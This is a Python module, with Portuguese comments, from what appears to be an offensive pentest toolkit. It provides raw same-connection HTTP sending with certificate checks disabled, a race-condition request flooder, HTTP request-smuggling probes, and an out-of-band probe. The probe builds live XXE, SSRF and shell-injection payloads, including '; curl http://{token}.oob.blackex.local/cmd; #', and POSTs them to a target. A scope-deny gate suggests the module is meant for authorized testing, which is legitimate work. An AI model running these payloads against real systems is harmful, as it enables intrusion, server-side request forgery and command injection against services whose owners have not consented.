"""Exploracao ofensiva avancada (ARTEX): raw HTTP, race HTTP, OOB, desync.

- raw_http: bytes exatos na saida, 1..4 requests na MESMA conexao TCP/TLS
  (o padrao do raw_wire do ARTEX: controle total, proxy nao reescreve).
- race_http: N requests simultaneos para detectar condicao de corrida
  (mesmo pacote, mesma conexao quando possivel).
- oob_probe: deteccao out-of-band (o alvo busca um recurso que so o
  probe conhece — o subdominio unico confirma a execucao).
- desync_probe: diferencial de WAF (CL.TE / TE.CL / TE.TE) em codigo.
Tudo com evidencia capturada e gate RoE (deny) antes.
"""
from __future__ import annotations

import json
import secrets
import socket
import ssl
import threading
from dataclasses import dataclass
import time
from urllib.parse import urlsplit

from blackex_artex.gate import escopo_permite, RECUSA


class ForaDoEscopo(RuntimeError):
    pass


def _checar(host: str) -> None:
    if not escopo_permite(host):
        raise ForaDoEscopo(f"{RECUSA} alvo em deny no escopo: {host}.")


@dataclass
class RespostaRaw:
    status: int = 0
    corpo: str = ""
    raw: str = ""
    erro: str = ""


def raw_http(url: str, requests: list[str], timeout: float = 15.0,
             tls: bool | None = None) -> list[RespostaRaw]:
    """Envia requests HTTP CRUS (bytes exatos) na MESMA conexao.

    `requests` sao strings completas ("GET /path HTTP/1.1\\r\\nHost: x\\r\\n\\r\\n").
    Respostas sao separadas por Content-Length/chunked quando possivel;
    caso contrario, um read por janela de tempo.
    """
    sp = urlsplit(url)
    host = (sp.hostname or "").lower()
    _checar(host)
    porta = sp.port or (443 if (sp.scheme == "https") else 80)
    if tls is None:
        tls = sp.scheme == "https"
    saidas: list[RespostaRaw] = []
    sock = None
    try:
        sock = socket.create_connection((host, porta), timeout=timeout)
        if tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)
        sock.settimeout(timeout)
        for req in requests[:4]:
            dados = req.encode("utf-8") if isinstance(req, str) else req
            sock.sendall(dados)
            bruto = b""
            deadline = time.monotonic() + timeout
            while time.monotonic() < deadline:
                try:
                    bloco = sock.recv(65536)
                except socket.timeout:
                    break
                if not bloco:
                    break
                bruto += bloco
                if len(bruto) > 1_000_000:
                    break
                # tenta separar por Content-Length no cabecalho
                if b"\r\n\r\n" in bruto:
                    cab, corpo = bruto.split(b"\r\n\r\n", 1)
                    m = None
                    for linha in cab.split(b"\r\n"):
                        if linha.lower().startswith(b"content-length:"):
                            m = int(linha.split(b":", 1)[1].strip())
                            break
                    if m is not None and len(corpo) >= m:
                        break
            texto = bruto.decode("utf-8", "replace")
            status = 0
            primeira = texto.split("\r\n", 1)[0] if texto else ""
            if primeira.startswith("HTTP/"):
                partes = primeira.split(" ")
                if len(partes) >= 2:
                    try:
                        status = int(partes[1])
                    except ValueError:
                        status = 0
            saidas.append(RespostaRaw(status=status, corpo=texto.split("\r\n\r\n", 1)[-1],
                                      raw=texto[:60_000]))
    except Exception as e:
        saidas.append(RespostaRaw(erro=f"{type(e).__name__}: {e}"))
    finally:
        if sock:
            try:
                sock.close()
            except Exception:
                pass
    return saidas


def race_http(url: str, request: str, n: int = 20, timeout: float = 15.0) -> dict:
    """N requests SIMULTANEOS do mesmo pacote (condicao de corrida).
    Mede o espalhamento de tempo e as respostas diferentes."""
    sp = urlsplit(url)
    host = (sp.hostname or "").lower()
    _checar(host)
    resultados: list[dict] = []
    lock = threading.Lock()

    def um(idx: int) -> None:
        t0 = time.monotonic()
        rs = raw_http(url, [request], timeout=timeout)
        dt = (time.monotonic() - t0) * 1000
        with lock:
            resultados.append({"i": idx, "status": rs[0].status if rs else 0,
                               "dt_ms": round(dt, 1),
                               "len": len(rs[0].corpo) if rs else 0})

    inicio = time.monotonic()
    threads = [threading.Thread(target=um, args=(i,)) for i in range(max(1, min(n, 50)))]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=timeout + 10)
    total_ms = (time.monotonic() - inicio) * 1000
    statuses = [r["status"] for r in resultados]
    janela = max((r["dt_ms"] for r in resultados), default=0) - \
        min((r["dt_ms"] for r in resultados), default=0)
    respostas_distintas = len({(r["status"], r["len"]) for r in resultados})
    return {"enviados": len(resultados), "total_ms": round(total_ms, 1),
            "janela_ms": round(janela, 1),
            "statuses": sorted(set(statuses)),
            "respostas_distintas": respostas_distintas,
            # corrida provavel: respostas distintas dentro de uma janela curta
            "corrida_provavel": respostas_distintas > 1 and janela < 1000}


def oob_probe(url: str, param: str, valor: str, callback_host: str = "",
              timeout: float = 20.0) -> dict:
    """Detecao out-of-band: injeta um subdominio unico em vetores classicos
    (XXE, SSRF, shell injection) e reporta o payload. A CONFIRMACAO real
    exige o callback server ouvindo DNS/HTTP do subdominio unico — a
    ferramenta gera o token e consulta o registro capturado."""
    sp = urlsplit(url)
    host = (sp.hostname or "").lower()
    _checar(host)
    token = secrets.token_hex(8)
    dominio = f"{token}." + (callback_host or "oob.blackex.local")
    payloads = {
        "xxe": f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://{dominio}/x">]><r>&x;</r>',
        "ssrf": f"http://{dominio}/probe",
        "cmd": f"; curl http://{dominio}/cmd; #",
        "ssti": f"{{{{ ''.__class__.__mro__[1].__subclasses__() }}}}",  # placeholder seguro
    }
    escolhido = {"xxe": payloads["xxe"], "ssrf": payloads["ssrf"],
                 "cmd": payloads["cmd"]}.get(param.lower(), payload_ssti_ou_vazio())
    from blackex_decepticon.ofensivo import blackex_http_probe
    r = blackex_http_probe("POST", url, body=escolhido)
    return {"token": token, "dominio": dominio, "payload": escolhido[:500],
            "resposta": json.loads(r) if r.startswith("{") else r,
            "nota": ("confirmacao real exige resolver o subdominio no callback: "
                     "consulte bx_trocas depois do fetch do alvo")}


def payload_ssti_ou_vazio() -> str:
    return ""


def desync_probe(host: str, porta: int = 80, tls: bool = False,
                 timeout: float = 10.0) -> dict:
    """Diferencial de desincronizacao (CL.TE / TE.CL / TE.TE) decidido em
    codigo: tres requests na mesma conexao, compara os tempos/status."""
    _checar(host)
    corpo = "x"
    base = (f"POST / HTTP/1.1\r\nHost: {host}\r\nContent-Type: "
            f"application/x-www-form-urlencoded\r\n")
    variantes = {
        "CL.TE": base + "Content-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
        "TE.CL": base + "Transfer-Encoding: chunked\r\nContent-Length: 4\r\n\r\n0\r\n\r\n",
        "TE.TE": base + "Transfer-Encoding: chunked\r\nTransfer-encoding: cow\r\n\r\n0\r\n\r\n",
    }
    tempos: dict[str, float] = {}
    statuses: dict[str, int] = {}
    for nome, req in variantes.items():
        t0 = time.monotonic()
        rs = raw_http(f"{'https' if tls else 'http'}://{host}:{porta}/", [req],
                      timeout=timeout, tls=tls)
        tempos[nome] = round((time.monotonic() - t0) * 1000, 1)
        statuses[nome] = rs[0].status if rs else 0
    desigual = len(set(statuses.values())) > 1 or (
        max(tempos.values()) - min(tempos.values()) > 2000)
    return {"tempos_ms": tempos, "statuses": statuses,
            "desync_provavel": desigual,
            "nota": "confirmacao exige fechamento de conexao e re-teste"}
